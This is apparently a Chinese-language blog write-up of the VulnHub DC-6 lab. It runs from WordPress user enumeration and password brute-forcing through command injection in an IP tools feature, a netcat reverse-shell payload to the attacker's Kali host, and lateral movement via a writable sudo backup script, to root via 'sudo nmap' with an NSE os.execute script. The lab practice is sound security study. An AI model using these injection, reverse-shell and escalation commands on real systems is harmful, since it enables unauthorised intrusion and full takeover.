+++
title = "VulnHub DC-6 靶机渗透笔记"
date = 2026-11-29T04:36:00+08:00
draft = false
tags = ["VulnHub", "DC-6", "WordPress", "命令注入", "提权", "渗透测试"]
categories = ["渗透测试"]
summary = "VulnHub DC-6 通关记录：WordPress 用户枚举与爆破、IP tools 命令注入拿 shell、从 mark 的待办文件找到 graham 密码，利用可写的 backups.sh 切到 jens，再用 jens 的 sudo nmap + NSE 脚本拿到 root。"
ShowToc = true
TocOpen = false
+++

> 环境：VMware Workstation · 靶机：VulnHub DC-6（192.168.72.134）｜ 攻击机：Kali Linux（192.168.72.128）｜ 目标：从 WordPress 入口拿到 shell，最终通过 sudo 脚本和 nmap 提权到 root

## 写在前面

DC-6 的入口是 WordPress。先枚举用户、爆破出一个后台账号，再从后台的 IP tools 功能找到命令注入；拿到 www-data 后，从 `/home/mark` 的待办文件里找到 graham 的密码，SSH 登录后利用一个可写的 sudo 备份脚本切到 jens，最后用 jens 的 `sudo nmap` 执行 NSE 脚本拿到 root。

这篇按实际操作顺序记录，包括 WordPress 枚举、命令注入、sudo 脚本和 nmap NSE 提权。

## Flag 清单

| Flag | 位置 | 说明 |
|---|---|---|
| final | `/root` | 最终 flag |

## 1. 信息收集

找到 DC-6 的 IP：

![01.png](01.png)

发现打开了 22 和 80 端口：

![02.png](02.png)

浏览器访问网站，发现大量内容使用了 `http://wordy` 指向本机，导致大量资源无法找到：

![03.png](03.png)

在 `/etc/hosts` 中添加 DNS 信息：

![04.png](04.png)

```text
192.168.72.134  wordy
```

成功进入：

![05.png](05.png)

## 2. WordPress 用户枚举与登录

使用 wpscan 爆破，找到 5 个用户名和 `mark` 用户的密码：

![06.png](06.png)

枚举出的用户包括：

```text
admin
jens
graham
mark
sarah
```

成功登录 WordPress 后台：

![07.png](07.png)

在创建新内容时发现，当前用户没有上传权限：

![08.png](08.png)

在监视器里排除“用户登录失败”事件后，没有发现其他用户的活动记录，因此无法利用 XSS 获取其他用户/管理员会话：

![09.png](09.png)

## 3. IP tools 命令注入

找到一个 IP 查询域名工具：

![10.png](10.png)

在输入框中尝试：

```text
127.0.0.1|ls
```

发现可以命令执行：

![11.png](11.png)

由于输入框有字数限制，使用 Burp 抓包并修改，发送反弹 shell：

![12.png](12.png)

```text
0.0.0.0|nc 192.168.72.128 2333 -e /bin/bash
```

Kali 上监听：

```bash
nc -lvvp 2333
```

收到 `www-data` 的 shell：

![13.png](13.png)

## 4. 信息收集与横向

查找 SUID 文件：

![14.png](14.png)

尝试查看 sudo 列表，但被要求输入密码：

![15.png](15.png)

在 `/home` 下看到用户目录：

![16.png](16.png)

根据提示在 `/home/jens` 下找到 `backups.sh`：

![17.png](17.png)

脚本内容：

```bash
#!/bin/bash
tar -czf backups.tar.gz /var/www/html
```

在 `mark` 目录下找到待办文件：

![18.png](18.png)

```bash
cd /home/mark/stuff
cat things-to-do.txt
```

其中记录了 graham 的密码。尝试用它登录 WordPress，但失败了：

![19.png](19.png)

于是尝试用该密码登录 SSH：

![20.png](20.png)

```bash
ssh graham@192.168.72.134
```

登录成功，确认系统是 Debian，内核为 `4.9.0-8-amd64`。

## 5. sudo 规则与可写脚本

使用 `sudo -l` 查看 graham 允许运行的内容：

![21.png](21.png)

```text
User graham may run the following commands on dc-6:
    (jens) NOPASSWD: /home/jens/backups.sh
```

也就是说，graham 可以免密以 `jens` 身份运行 `/home/jens/backups.sh`。

继续检查发现，graham 对 `backups.sh` 有写权限：

![22.png](22.png)

```bash
echo 'a' > backups.sh
cat backups.sh
```

既然脚本内容可控，就可以让 jens 执行任意命令。

## 6. 从 jens 到 root

先把脚本改成 `sudo -l`，看看 jens 的权限：

```bash
echo 'sudo -l' > backups.sh
sudo -u jens ./backups.sh
```

![23.png](23.png)

结果发现 jens 可以以 root 身份免密使用 nmap：

```text
User jens may run the following commands on dc-6:
    (root) NOPASSWD: /usr/bin/nmap
```

确认 nmap 版本：

![24.png](24.png)

```bash
nmap -v
```

版本是 **Nmap 7.40**。

### 用 NSE 脚本执行命令

Nmap 的 `--script` 会加载 Lua 脚本，Lua 的 `os.execute()` 可以直接执行系统命令。

创建 NSE 脚本：

```bash
echo 'os.execute("/bin/sh")' > /tmp/nse_root.nse
```

把备份脚本改成调用 nmap：

```bash
echo 'sudo nmap --script=/tmp/nse_root.nse' > backups.sh
```

再以 jens 身份执行：

```bash
sudo -u jens ./backups.sh
```

nmap 以 root 运行，加载 NSE 后执行 `/bin/sh`，拿到 root shell：

![25.png](25.png)

```text
# root
```

## 7. 最终 Flag

获得 flag：

![26.png](26.png)

## 总结

DC-6 的核心链路：

```text
WordPress 用户枚举
→ wpscan 爆破出 mark 的密码
→ 后台 IP tools 命令注入
→ www-data shell
→ /home/mark 待办文件泄露 graham 密码
→ SSH 登录 graham
→ graham 可写 backups.sh，且能 sudo 以 jens 运行
→ 脚本内 sudo -l 发现 jens 可 sudo nmap
→ nmap NSE os.execute("/bin/sh")
→ root
```

两个关键点：

1. **可写的 sudo 脚本等于任意代码执行**：sudo 只校验路径，不校验脚本内容。
2. **不要给普通用户 sudo nmap**：NSE 脚本本身就是代码执行能力，`sudo nmap` 很容易变成 root shell。
